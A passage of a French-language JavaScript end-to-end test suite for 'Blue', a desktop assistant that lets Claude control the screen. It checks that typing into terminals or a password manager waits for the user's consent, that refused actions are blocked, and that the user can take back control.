        'les garde-fous passent par la carte de l\'accord : le raccourci qui ouvre ' + (process.platform === 'darwin' ? 'Spotlight' : process.platform === 'win32' ? 'Exécuter' : 'un terminal') + ', refusé, n\'est pas joué, ni la frappe qui le suit, et Claude reçoit une erreur claire ; une adresse de courriel absente de la tâche attend « Oui », puis n\'est plus redemandée' + (REEL ? ', et arrive dans le champ' : ''),
        { carteRac, non: !!nonG, carteAdr, oui: !!ouiG, finG, cartesG, n: claude.requetes.length - avantG, resultats: [g0, g1, g2, g3, g6].map(x => [x.tool_use_id, x.is_error, x.content]), champ: champG, entrees: entreesG.map(c => c.f), textes: notesG.filter(c => c.f === 'texte').map(c => c.t) });
      /* l'application au premier plan (I37), simulée en essai (blueEtat.pilote.premierPlan) : le clavier irait à un
         terminal de ce système, un clic au champ de la fenêtre d'essai. Claude clique dans le champ (joué), puis tape :
         une carte, « Non » : ni la frappe ni la touche qui la suit ne partent (ni notées en essai) ; au tour suivant, une
         frappe est refusée sans carte. Puis une autre tâche, un gestionnaire de mots de passe au premier plan : une
         carte, « Oui », la frappe part, et la suivante sans carte (sous Linux et Windows, pour de vrai dans le champ) */
      const TERMS = { win32: [{ nom: 'WindowsTerminal', classe: 'CASCADIA_HOSTING_WINDOW_CLASS' }, 'Windows Terminal'], darwin: [{ nom: 'Terminal', classe: 'com.apple.Terminal' }, 'le Terminal'], linux: [{ nom: 'gnome-terminal-server', classe: 'Gnome-terminal' }, 'le Terminal de GNOME'] };
      const KEES = { win32: { nom: 'KeePassXC', classe: 'Qt5QWindowIcon' }, darwin: { nom: 'KeePassXC', classe: 'org.keepassxc.keepassxc' }, linux: { nom: 'keepassxc', classe: 'KeePassXC' } };
      const [TERM, NOM_TERM] = TERMS[process.platform] || TERMS.linux, KEE = KEES[process.platform] || KEES.linux, CHAMP_APP = { nom: 'blue-essai', classe: 'blue-essai' };
      const reAppT = new RegExp('^Je peux agir dans ' + NOM_TERM + ', un terminal, qui lance des commandes \\?'), reAppK = /^Je peux agir dans KeePassXC, un gestionnaire de mots de passe \?/;
      const attendreCarte = async (re, avant) => { await page.waitForFunction(([s, n]) => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => new RegExp(s).test(x.textContent)), [re.source, avant], { timeout: 20000 }).catch(() => {}); };
      await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('window.vu = []; document.getElementById("champ").value = ""; true'));
      await app.evaluate((e, o) => { global.blueEtat.pilote.premierPlan = o; }, { app: TERM, sous: CHAMP_APP });
      const avantP = claude.requetes.length, notesAvantP = await app.evaluate(() => global.blueEtat.pilote.entrees.length), repsAvantP = (await reps()).length;
      claude.scenario = tour => tour === 0 ? [action('p1', 'left_click', { coordinate: versCapture(geo.champ) }), action('p2', 'type', { text: 'nettoie le dossier' }), action('p3', 'key', { text: 'Return' })]
        : tour === 1 ? [action('p4', 'type', { text: 'encore' })]
        : [{ type: 'text', text: 'Je n\'ai rien tapé dans le terminal.' }];
      r = await dire('Prends la main et tape une commande dans le terminal');
      const okP = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okP) await okP.evaluate(b => b.click());
      await attendreCarte(reAppT, repsAvantP);
      const carteT = (await reps()).slice(repsAvantP).some(t => reAppT.test(t)), nonP = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 8000 }).catch(() => null);
      if (nonP && carteT) await nonP.evaluate(b => b.click());
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Je n'ai rien tapé dans le terminal\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
      const repsP = (await reps()).slice(repsAvantP), cartesP = repsP.filter(t => /^Je peux /.test(t));
      const champP = await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('({ vu: window.vu, valeur: document.getElementById("champ").value })'));
      const notesP = await app.evaluate((e, n) => global.blueEtat.pilote.entrees.slice(n), notesAvantP);
      const resP = k => ((((claude.requetes[avantP + k] || { corps: {} }).corps.messages || []).slice(-1)[0] || { content: [] }).content) || [];
      const deP = (k, id) => (Array.isArray(resP(k)) && resP(k).find(x => x.tool_use_id === 'toolu_' + id)) || {};
      const [q1, q2, q3, q4] = [[1, 'p1'], [1, 'p2'], [1, 'p3'], [2, 'p4']].map(([k, id]) => deP(k, id));
      chk(carteT && !!nonP && cartesP.length === 1 && claude.requetes.length === avantP + 3 && repsP.some(t => /Je n'ai rien tapé dans le terminal/.test(t))
        && q1.content === 'OK' && q2.is_error === true && q2.toolset_name === 'computer' && new RegExp('^Non jouée : la personne refuse que tu agisses dans ' + NOM_TERM + ' \\(un terminal\\)\\.').test(q2.content)
        && q3.is_error === true && /plus tôt dans ce tour/.test(q3.content) && q4.is_error === true && new RegExp('^Non jouée : la personne a déjà refusé que tu agisses dans ' + NOM_TERM + ' dans cette tâche\\.').test(q4.content)
        && (REEL ? champP.vu.includes('champ') && champP.valeur === '' : notesP.length > 0 && notesP.every(c => /^(bouger|bouton|souris)$/.test(c.f))),
        'une frappe qui irait à un terminal au premier plan (' + NOM_TERM + ') attend la carte ; refusée, elle ne part pas, ni la touche qui la suit, ni une frappe plus tard, sans nouvelle carte ; le clic dans une autre fenêtre est joué',
        { carteT, non: !!nonP, cartesP, n: claude.requetes.length - avantP, resultats: [q1, q2, q3, q4].map(x => [x.tool_use_id, x.is_error, x.content]), champ: champP, entrees: notesP.map(c => c.f) });
      /* un gestionnaire de mots de passe au premier plan : « Oui », la frappe part, et la suivante sans carte */
      await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('window.vu = []; document.getElementById("champ").value = ""; true'));
      await app.evaluate((e, o) => { global.blueEtat.pilote.premierPlan = o; }, { app: KEE, sous: CHAMP_APP });
      const avantK = claude.requetes.length, notesAvantK = await app.evaluate(() => global.blueEtat.pilote.entrees.length), repsAvantK = (await reps()).length;
      claude.scenario = tour => tour === 0 ? [action('k1', 'left_click', { coordinate: versCapture(geo.champ) }), action('k2', 'type', { text: 'abc' }), action('k3', 'type', { text: 'def' })]
        : [{ type: 'text', text: 'J\'ai écrit dans le champ.' }];
      r = await dire('Prends la main et écris dans la fenêtre d\'essai');
      const okK = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okK) await okK.evaluate(b => b.click());
      await attendreCarte(reAppK, repsAvantK);
      const carteK = (await reps()).slice(repsAvantK).some(t => reAppK.test(t)), ouiK = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (ouiK && carteK) await ouiK.evaluate(b => b.click());
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /J'ai écrit dans le champ\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
      await app.evaluate(() => { delete global.blueEtat.pilote.premierPlan; });
      const cartesK = (await reps()).slice(repsAvantK).filter(t => /^Je peux /.test(t));
      const champK = await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('({ vu: window.vu, valeur: document.getElementById("champ").value })'));
      const notesK = await app.evaluate((e, n) => global.blueEtat.pilote.entrees.slice(n), notesAvantK);
      const resK = (((claude.requetes[avantK + 1] || { corps: {} }).corps.messages || []).slice(-1)[0] || { content: [] }).content || [];
      chk(carteK && !!ouiK && cartesK.length === 1 && claude.requetes.length === avantK + 2 && Array.isArray(resK) && resK.length === 3 && resK.every(x => x.content === 'OK' && !x.is_error)
        && (REEL ? champK.vu.includes('champ') && champK.valeur === 'abcdef' : notesK.filter(c => c.f === 'texte').map(c => c.t).join() === 'abc,def'),
        'une frappe qui irait à un gestionnaire de mots de passe au premier plan attend la carte ; acceptée, elle part' + (REEL ? ' (dans le champ, pour de vrai)' : '') + ', et la suivante sans nouvelle carte',
        { carteK, oui: !!ouiK, cartesK, n: claude.requetes.length - avantK, resultats: Array.isArray(resK) ? resK.map(x => [x.tool_use_id, x.is_error, x.content]) : resK, champ: champK, textes: notesK.filter(c => c.f === 'texte').map(c => c.t) });
      /* reprendre la main : Claude attend, la personne bouge la souris (sous Linux, par XTest), la tâche s'arrête ; cette
         fois, les réglages ne donnent pas de prix */
      const avantArret = claude.requetes.length;
      reglage({ pilote: { url: BASE.pilote.url, modele: BASE.pilote.modele } });
      claude.scenario = () => [action(9, 'wait', { duration: 12 })];
      r = await dire('Prends la main et attends un moment dans la fenêtre d\'essai');
      const ok2 = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (ok2) await ok2.evaluate(b => b.click());
      await new Promise(r => setTimeout(r, 2500));
      /* un rappel sonne pendant la tâche : l'écran part vers Claude, la notification ne dit pas ce qu'elle annonce */
      const nTache = (await notes()).length, idsTache = await programmerRappels([['poster le colis', 6e4]]);
      await app.evaluate((e, id) => global.blueEtat.declencher(id), idsTache[0]); await attendre(600);
      const notesTache = (await notes()).slice(nTache).map(x => x.corps), pendantTache = (await reps()).filter(t => /poster le colis/.test(t)).length;
      if (REEL && aide) await aide.envoyer({ f: 'bouger', x: 900, y: 300 }).catch(() => {});
      else await page.evaluate(() => window.bureau.pilote && window.bureau.pilote.arreter()).catch(() => {});
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Vous avez repris la main/.test(x.textContent)), null, { timeout: 10000 }).catch(() => {});
      const arret = await app.evaluate(() => global.blueEtat.pilote ? { arrets: global.blueEtat.pilote.arrets.slice(), halo: global.blueEtat.pilote.halo } : { arrets: [], halo: null });
      const finArret = await page.evaluate(() => { const l = [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent); return l.find(t => /Vous avez repris la main/.test(t)) || l.pop() || ''; });
      chk(/Vous avez repris la main/.test(finArret) && arret.arrets.pop() === (REEL ? 'souris' : 'arreter') && arret.halo === false && claude.requetes.length === avantArret + 1, REEL ? 'la souris bougée par la personne reprend la main : la tâche s\'arrête aussitôt, sans attendre la fin de l\'action' : '« Arrêter » reprend la main : la tâche s\'arrête', { finArret, arret });
      /* une tâche arrêtée dit aussi ce qu'elle a demandé (un tour, la première capture, aucune action) ; sans prix dans
         les réglages, pas de prix */
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Vous avez repris la main[^]*Pour cette tâche :[^]*écrits\./.test(x.textContent)), null, { timeout: 10000 }).catch(() => {});
      const compteArret = ((await reps()).find(t => /Vous avez repris la main/.test(t)) || '').replace(/\s+/g, ' ');
      const bArret = (await app.evaluate(() => (global.blueEtat.pilote.bilans || []).slice())).pop() || {}, jA = bArret.jetons || {};
      chk(/^Vous avez repris la main : j'arrête\. Pour cette tâche : 1 capture envoyée, environ 5 500 jetons lus, et 400 écrits\.$/.test(compteArret)
        && bArret.fin === 'arrete' && bArret.actions === 0 && bArret.captures === 1 && jA.entree === 1500 && jA.ecriture === 4000 && jA.lecture === 0 && jA.sortie === 400 && bArret.cout === null,
        'une tâche arrêtée dit aussi ce qu\'elle a demandé (la première capture, les jetons de son tour) ; sans prix dans les réglages, pas de prix', { compteArret, bilan: bArret });
      await ditEnEntier(/^Rappel : poster le colis/);
      const apresTache = await reps(), reprisT = apresTache.findIndex(t => /Vous avez repris la main/.test(t)), colisT = apresTache.findIndex(t => /^Rappel : poster le colis\./.test(t));
      chk(notesTache.length === 1 && notesTache[0] === 'Un rappel : cliquez pour le voir (la tâche s\'arrêtera).' && !pendantTache && reprisT >= 0 && colisT > reprisT && !claude.requetes.some(q => /poster le colis/.test(JSON.stringify(q.corps))),
        'un rappel pendant un pilotage : la notification part à l\'heure sans dire ce qu\'elle annonce (l\'écran part vers Claude), et Blue le dit à la fin de la tâche', { notesTache, pendantTache, reprisT, colisT });
      /* une adresse de service en http hors du poste est refusée */
      reglage({ pilote: { url: 'http://claude.exemple' } });
      r = await dire('Prends la main et remplis le formulaire de la fenêtre d\'essai');
      reglage();
      chk(/est refusée/.test(r) && claude.requetes.length === avantArret + 1, 'une adresse du service en http hors du poste est refusée', r);
      /* une concentration qui finit pendant un pilotage : les félicitations attendent la fin de la tâche, même quand une
         carte d'accord fait sortir Blue un moment (confiées à Blue, elles venaient sous la carte, au milieu de la tâche) */
      r = await dire('Concentre-moi 25 minutes'); await attendre(3000);
      const concP = lireRappels().find(x => x.type === 'concentration');
      await page.evaluate(() => window.blue.ouvrir()); await attendre(600);
      const repsAvantB = (await reps()).length, avantB = claude.requetes.length, reB = /^Je peux enregistrer le document \?/;
      claude.scenario = tour => tour === 0 ? [{ type: 'tool_use', id: 'toolu_b1', name: 'demander_accord', input: { action: 'enregistrer le document' } }] : [{ type: 'text', text: 'Le document est enregistré.' }];
      r = await dire('Prends la main et enregistre le document de la fenêtre d\'essai');
      const okB = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okB) await okB.evaluate(b => b.click());
      /* la tâche commence (le halo) ; la concentration finit */
      for (let i = 0; i < 100 && !(await app.evaluate(() => !!(global.blueEtat.pilote && global.blueEtat.pilote.halo))); i++) await attendre(100);
      const finieB = await app.evaluate((e, id) => !!(global.blueEtat.declencher && global.blueEtat.declencher(id)), concP ? concP.id : '');
      /* la carte de l'accord, écrite en entier ; puis le temps qu'un signal confié à Blue vienne (il attend au plus que
         la personne ait fini de taper, 3 s après un geste) */
      await attendreCarte(reB, repsAvantB);
      await page.waitForFunction(() => !window.blue.ile.engine.parle, null, { timeout: 8000 }).catch(() => {}); await attendre(4500);
      const pendantB = (await reps()).slice(repsAvantB).filter(t => /^Bravo : 25 minutes de concentration/.test(t)).length;
      /* « Oui » : la dernière carte, où qu'elle soit dans le fil */
      const ouiB = await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-ok]')].pop(); if (b) b.click(); return !!b; });
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Le document est enregistré\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
      /* des félicitations de cette tâche (celles de la concentration d'avant, plus haut dans le fil, ne comptent pas),
         écrites en entier */
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /^Bravo : 25 minutes de concentration/.test(x.textContent)), repsAvantB, { timeout: 15000 }).catch(() => {});
      await page.waitForFunction(() => !document.getElementById('blueQ').disabled && !window.blue.ile.engine.parle, null, { timeout: 8000 }).catch(() => {}); await attendre(400);
      const apresB = (await reps()).slice(repsAvantB), finB = apresB.findIndex(t => /^Le document est enregistré\./.test(t)), bravoB = apresB.findIndex(t => /^Bravo : 25 minutes de concentration/.test(t));
      const etatB = await discretDe(), encoreB = await gestesDe(/^Bravo : 25 minutes de concentration/);
      chk(!!concP && finieB && ouiB && !pendantB && finB >= 0 && bravoB > finB && apresB.filter(t => /^Bravo : 25 minutes/.test(t)).length === 1 && claude.requetes.length === avantB + 2
        && encoreB.length === 1 && encoreB[0][1] === 'Concentre-moi 25 minutes' && etatB.discret === false && !lireRappels().some(x => x.type === 'concentration'),
        'une concentration qui finit pendant un pilotage : ses félicitations attendent la fin de la tâche, même quand une carte d\'accord fait sortir Blue', { concP: !!concP, finieB, ouiB, pendantB, finB, bravoB, n: claude.requetes.length - avantB, encoreB, etatB, reps: apresB.map(t => t.slice(0, 60)) });
      /* un accord resté sans réponse (l'attente raccourcie en essai à 1,5 s, blueEtat.pilote.attenteAccord) : la tâche
         continue sans lui, et Blue se remet aussitôt de côté (sous Linux, rien d'autre ne le tient hors des captures) ; il
         restait sorti, le fil à l'écran. Puis sa carte, restée dans le fil, ne change plus rien : « Oui » dit qu'il est
         trop tard (la carte, « Non enregistré. »), et Blue n'en devient pas discret (il le devenait, sans tâche, jusqu'au
         redémarrage) */
      await app.evaluate(() => { global.blueEtat.pilote.attenteAccord = 1500; });
      const repsAvantS = (await reps()).length, avantS = claude.requetes.length, reS = /^Je peux imprimer le document \?/;
      claude.scenario = tour => tour === 0 ? [{ type: 'tool_use', id: 'toolu_s1', name: 'demander_accord', input: { action: 'imprimer le document' } }]
        : tour === 1 ? [action('s2', 'wait', { duration: 3 })]
        : [{ type: 'text', text: 'Je n\'ai rien imprimé.' }];
      r = await dire('Prends la main et imprime le document de la fenêtre d\'essai');
      const okS = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okS) await okS.evaluate(b => b.click());
      await attendreCarte(reS, repsAvantS);
      /* personne ne répond : passé l'attente, la tâche reprend (sa deuxième requête), et Claude attend 3 s */
      for (let i = 0; i < 100 && claude.requetes.length < avantS + 2; i++) await attendre(100);
      await attendre(400);
      const pendantS = await discretDe(), tacheS = await app.evaluate(() => !!(global.blueEtat.pilote && global.blueEtat.pilote.halo));
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Je n'ai rien imprimé\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 15000 }).catch(() => {});
      await page.waitForFunction(() => !window.blue.ile.engine.parle, null, { timeout: 8000 }).catch(() => {}); await attendre(400);
      const ouiS = await page.evaluate(s => { const c = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => new RegExp(s).test(x.textContent)).pop(), b = c && c.querySelector('.blue-carte [data-ok]'); if (!b || b.disabled) return false; b.click(); return true; }, reS.source);
      await page.waitForFunction(() => /^Trop tard/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '') && !window.blue.ile.engine.parle, null, { timeout: 8000 }).catch(() => {});
      await attendre(600);
      const apresS = await discretDe(), finS = await page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(r => ((r.querySelector('.blue-txt') || {}).textContent || '')), repsAvantS);
      const statutS = await page.evaluate(s => { const c = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => new RegExp(s).test(x.textContent)).pop(), m = c && c.querySelector('.blue-carte-m'); return m ? m.textContent : ''; }, reS.source);
      await app.evaluate(() => { delete global.blueEtat.pilote.attenteAccord; });
      chk(!!okS && tacheS && pendantS.discret === true && ouiS && finS[finS.length - 1] === 'Trop tard : cette demande n\'attend plus de réponse.' && statutS === 'Non accordé.' && apresS.discret === false && claude.requetes.length === avantS + 3,
        'un accord resté sans réponse : la tâche continue sans lui, et Blue se remet aussitôt de côté ; sa carte, restée dans le fil, ne change plus rien (« Oui » dit qu\'il est trop tard), et Blue n\'en devient pas discret', { carte: !!okS, tacheS, pendantS, ouiS, statutS, apresS, n: claude.requetes.length - avantS, fin: finS.map(t => t.slice(0, 70)) });
      {
        /* un signal que le cœur garde avant la tâche : confié pendant que la personne tape dans son champ, il attend
           qu'elle ait fini ; la tâche commence, Blue discret, il attend encore. La carte d'un accord fait sortir Blue, qui
           reste discret : le signal attend toujours (il venait sous la carte, au milieu de la tâche), et la carte sert ;
           après « Oui », Blue se cache de nouveau, et le signal vient après la réponse de la fin de la tâche */
        const avantSg = (await reps()).length, avantClaude = claude.requetes.length, reSg = /^Je peux ranger le bureau \?/, sig = /^Un signal gardé avant la tâche\./;
        claude.scenario = tour => tour === 0 ? [{ type: 'tool_use', id: 'toolu_g1', name: 'demander_accord', input: { action: 'ranger le bureau' } }]
          : tour === 1 ? [action('g2', 'wait', { duration: 2 })]
          : [{ type: 'text', text: 'Le bureau est rangé.' }];
        r = await dire('Prends la main et range le bureau de la fenêtre d\'essai');
        await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
        const confie = await page.evaluate(() => {
          window.montresSg = 0; document.addEventListener('blue:signal', e => { if (e.detail && e.detail.etape === 'montre') window.montresSg++; });
          const q = document.getElementById('blueQ'), ok = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]');
          q.focus(); q.dispatchEvent(new KeyboardEvent('keydown', { key: 'e', bubbles: true }));
          window.blue.signaler('Un signal gardé avant la tâche.');
          const garde = window.montresSg === 0;
          if (ok) ok.click();
          return { ok: !!ok, garde: garde };
        });
        /* la carte de l'accord, écrite en entier ; puis le temps qu'un signal confié à Blue vienne (3 s après le geste) */
        await attendreCarte(reSg, avantSg);
        await page.waitForFunction(() => !window.blue.ile.engine.parle, null, { timeout: 8000 }).catch(() => {}); await attendre(4500);
        const pendantSg = await page.evaluate(s => ({ vu: [...document.querySelectorAll('#blueIle .blue-rep')].some(x => new RegExp(s).test(x.textContent)), montres: window.montresSg, discret: window.blue.discret(), mode: window.blue.ile.mode }), sig.source);
        const ouiSg = await page.evaluate(s => { const c = [...document.querySelectorAll('#blueIle .blue-rep')].filter(x => new RegExp(s).test(x.textContent)).pop(), b = c && c.querySelector('.blue-carte [data-ok]'); if (!b || b.disabled) return false; b.click(); return true; }, reSg.source);
        /* « Oui » : la tâche reprend (Claude attend 2 s), Blue caché de nouveau */
        let cacheSg = null;
        for (let i = 0; i < 30 && !(cacheSg && cacheSg.mode === 'hidden'); i++) { await attendre(100); cacheSg = await page.evaluate(() => ({ mode: window.blue.ile.mode, discret: window.blue.discret() })); cacheSg.tache = await app.evaluate(() => !!(global.blueEtat.pilote && global.blueEtat.pilote.halo)); }
        await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Le bureau est rangé\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
        await page.waitForFunction(([s, n]) => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => new RegExp(s).test(x.textContent)), [sig.source, avantSg], { timeout: 15000 }).catch(() => {});
        await page.waitForFunction(() => !document.getElementById('blueQ').disabled && !window.blue.ile.engine.parle, null, { timeout: 8000 }).catch(() => {}); await attendre(400);
        const apresSg = (await reps()).slice(avantSg), finSg = apresSg.findIndex(t => /^Le bureau est rangé\./.test(t)), vientSg = apresSg.findIndex(t => sig.test(t)), etatSg = await discretDe();
        chk(confie.ok && confie.garde && !pendantSg.vu && pendantSg.montres === 0 && pendantSg.discret === true && pendantSg.mode === 'expanded' && ouiSg
          && !!cacheSg && cacheSg.mode === 'hidden' && cacheSg.discret === true && cacheSg.tache && finSg >= 0 && vientSg > finSg && apresSg.filter(t => sig.test(t)).length === 1 && claude.requetes.length === avantClaude + 3 && etatSg.discret === false,
          'un signal que Blue attendait de dire quand la tâche commence attend encore pendant la carte d\'un accord, où Blue sort sans cesser d\'être discret ; « Oui » sert, il se cache de nouveau, et le signal vient après la fin de la tâche', { confie, pendantSg, ouiSg, cacheSg, finSg, vientSg, n: claude.requetes.length - avantClaude, etatSg, reps: apresSg.map(t => t.slice(0, 60)) });
      }
      /* sous Linux, un caractère absent du clavier passe par une touche libre : la fenêtre doit voir la touche posée, puis
         lire la frappe avant qu'elle soit reprise ; sans ces attentes, un accent sur vingt se perdait ou devenait un autre,
         quand une lettre du clavier venait juste avant (« Blue a écrit ») : jamais entre deux accents */
      if (process.platform === 'linux' && aide) {
        const accents = 'aéb èc àd '.repeat(30);
        await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('document.getElementById("champ").value = ""; true'));
        for (const c of [{ f: 'bouger', x: geo.champ[0], y: geo.champ[1] }, { f: 'bouton', b: 1, bas: true }, { f: 'bouton', b: 1, bas: false }, { f: 'texte', t: accents }]) await aide.envoyer(c).catch(() => {});
        await new Promise(r => setTimeout(r, 300));
        const tape = await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('document.getElementById("champ").value'));
        chk(tape === accents, 'sous Linux, quatre-vingt-dix accents tapés entre des lettres, sur des touches libres, arrivent tous, chacun le bon', { lus: tape.length, voulus: accents.length, debut: tape.slice(0, 28) });
      }
      /* la vraie lecture de l'application au premier plan (I37), sous Linux (X11) et sous Windows : le processus d'aide
         répond, et sous un point du champ, il voit la fenêtre d'essai, de Blue lui-même (Electron sous Windows, la
         classe de l'application sous Linux) ; sous macOS, System Events demanderait une autorisation que la CI n'a pas */
      if (REEL && aide) {
        const k = geo.echelle || 1, nomApp = String(await app.evaluate(({ app }) => app.getName())).toLowerCase();
        const lu = await borneEssai(aide.envoyer({ f: 'premier', sous: true, x: Math.round(geo.champ[0] * k), y: Math.round(geo.champ[1] * k) }), 5000);
        const deBlue = a => !!a && (process.platform === 'win32' ? /^electron$/i.test(a.nom) : [a.nom, a.classe].some(v => String(v).toLowerCase() === nomApp));
        chk(lu && lu.ok === true && 'app' in lu && (lu.app === null || typeof lu.app === 'object') && deBlue(lu.sous),
          'le processus d\'aide dit l\'application au premier plan et celle sous un point : sous le champ, la fenêtre d\'essai (' + (process.platform === 'win32' ? 'Electron' : 'la classe « ' + nomApp + ' »') + ')', { lu, nomApp });
      }
      /* sous Linux, pour de vrai : une fausse fenêtre « xterm » (sa classe X11) prend le focus du clavier. Le processus
         d'aide la voit au premier plan et sous son point, et la fenêtre d'essai sous le champ, malgré le halo et Blue
         que les clics traversent. Puis Claude y clique : la carte vient de la vraie lecture, « Non » ; il y tape : refusé
         sans carte ; elle ne reçoit ni clic ni touche ; le clic de Claude dans le champ, lui, est joué */
      if (process.platform === 'linux' && REEL && aide) {
        const FX = [700, 500, 300, 200], dansX = [FX[0] + 150, FX[1] + 100];
        const fx = require('child_process').spawn('python3', ['-c', FAUSSE_FENETRE].concat(FX.map(String), ['xterm', 'XTerm']), { stdio: ['pipe', 'pipe', 'pipe'] }), recusX = [];
        let tamponX = '';
        fx.stdout.setEncoding('utf8'); fx.stdout.on('data', d => { tamponX += d; let i; while ((i = tamponX.indexOf('\n')) >= 0) { try { recusX.push(JSON.parse(tamponX.slice(0, i))); } catch (e) { } tamponX = tamponX.slice(i + 1); } });
        fx.on('error', () => {});
        for (let i = 0; i < 100 && !recusX.some(x => x.pret); i++) await attendre(50);
        const nomApp = String(await app.evaluate(({ app }) => app.getName())).toLowerCase();
        const luX = await borneEssai(aide.envoyer({ f: 'premier', sous: true, x: dansX[0], y: dansX[1] }), 5000), luC = await borneEssai(aide.envoyer({ f: 'premier', sous: true, x: geo.champ[0], y: geo.champ[1] }), 5000);
        const estX = a => !!a && a.nom === 'xterm' && a.classe === 'XTerm';
        chk(recusX.some(x => x.pret) && luX && estX(luX.app) && estX(luX.sous) && luC && estX(luC.app) && luC.sous && [luC.sous.nom, luC.sous.classe].some(v => String(v).toLowerCase() === nomApp),
          'sous Linux, le processus d\'aide lit la classe de la fenêtre au premier plan (le focus, sans gestionnaire de fenêtres) et celle de la fenêtre sous un point', { pret: recusX.some(x => x.pret), luX, luC, nomApp });
        await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('window.vu = []; true'));
        const avantX = claude.requetes.length, repsAvantX = (await reps()).length, reX = /^Je peux agir dans xterm, un terminal, qui lance des commandes \?/;
        claude.scenario = tour => tour === 0 ? [action('x1', 'left_click', { coordinate: versCapture(dansX) })]
          : tour === 1 ? [action('x2', 'type', { text: 'ls' })]
          : tour === 2 ? [action('x3', 'left_click', { coordinate: versCapture(geo.champ) })]
          : [{ type: 'text', text: 'Je n\'ai rien fait dans le terminal.' }];
        r = await dire('Prends la main et tape ls dans le terminal');
        const okX = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
        if (okX) await okX.evaluate(b => b.click());
        await page.waitForFunction(([s, n]) => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => new RegExp(s).test(x.textContent)), [reX.source, repsAvantX], { timeout: 20000 }).catch(() => {});
        const carteX = (await reps()).slice(repsAvantX).some(t => reX.test(t)), nonX = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 8000 }).catch(() => null);
        if (nonX && carteX) await nonX.evaluate(b => b.click());
        await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Je n'ai rien fait dans le terminal\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 20000 }).catch(() => {});
        await attendre(300);
        const cartesX = (await reps()).slice(repsAvantX).filter(t => /^Je peux /.test(t)), vuX = (await app.evaluate(() => global.essaiFenetre.webContents.executeJavaScript('window.vu'))) || [];
        const resX = k => ((((claude.requetes[avantX + k] || { corps: {} }).corps.messages || []).slice(-1)[0] || { content: [] }).content) || [];
        const deX = (k, id) => (Array.isArray(resX(k)) && resX(k).find(x => x.tool_use_id === 'toolu_' + id)) || {};
        const [y1, y2, y3] = [[1, 'x1'], [2, 'x2'], [3, 'x3']].map(([n, id]) => deX(n, id)), entreesX = recusX.filter(x => x.recu);
        chk(carteX && !!nonX && cartesX.length === 1 && claude.requetes.length === avantX + 4 && y1.is_error === true && /^Non jouée : la personne refuse que tu agisses dans xterm \(un terminal\)\./.test(y1.content)
          && y2.is_error === true && /^Non jouée : la personne a déjà refusé que tu agisses dans xterm/.test(y2.content) && y3.content === 'OK' && vuX.includes('champ') && !entreesX.length,
          'sous Linux, pour de vrai : un clic sur la fenêtre « xterm » attend la carte, refusé ; la frappe, au premier plan, est refusée sans carte ; elle ne reçoit rien ; le clic dans le champ est joué',
          { carteX, non: !!nonX, cartesX, n: claude.requetes.length - avantX, resultats: [y1, y2, y3].map(x => [x.tool_use_id, x.is_error, x.content]), vu: vuX, recus: entreesX });
        try { fx.stdin.write('fin\n'); fx.stdin.end(); } catch (e) { }
        await new Promise(r => { const t = setTimeout(() => { try { fx.kill(); } catch (e) { } r(); }, 2000); fx.once('exit', () => { clearTimeout(t); r(); }); });
      }
      await app.evaluate(() => { if (global.essaiFenetre) global.essaiFenetre.destroy(); });
      if (aide) aide.arreter();
    }

